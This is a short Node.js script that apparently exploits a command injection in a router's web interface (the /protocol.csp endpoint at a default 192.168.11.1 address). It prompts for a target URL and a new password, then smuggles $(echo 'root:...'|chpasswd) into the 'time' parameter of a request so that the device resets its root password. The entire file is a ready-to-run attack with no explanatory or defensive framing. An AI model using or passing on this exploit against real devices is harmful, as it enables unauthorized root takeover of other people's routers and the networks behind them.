const readline = require('node:readline/promises')


async function inject() {
    const scnnr = readline.createInterface({ input: process.stdin, output: process.stdout });

    let pass = ''
    let addr = await scnnr.question("Enter URL (default http://192.168.11.1): ").then((s) => {
        if (s && s != '') {
            return s
        }
        return 'http://192.168.11.1'
    })

    pass = await scnnr.question("Enter New Root Password: ")


    await fetch(`${addr}/protocol.csp?fname=system&opt=time_conf&time=$(echo "root:${pass}"|chpasswd)&math=0.35888583795248097&function=set`)
        .then(d => {
            if (d.ok) {
                console.log('Password changed')
            }else{
                console.log('Failed', d.statusText)
            }
        }).catch(err => console.log('Failed', err));
    scnnr.close()

}

inject()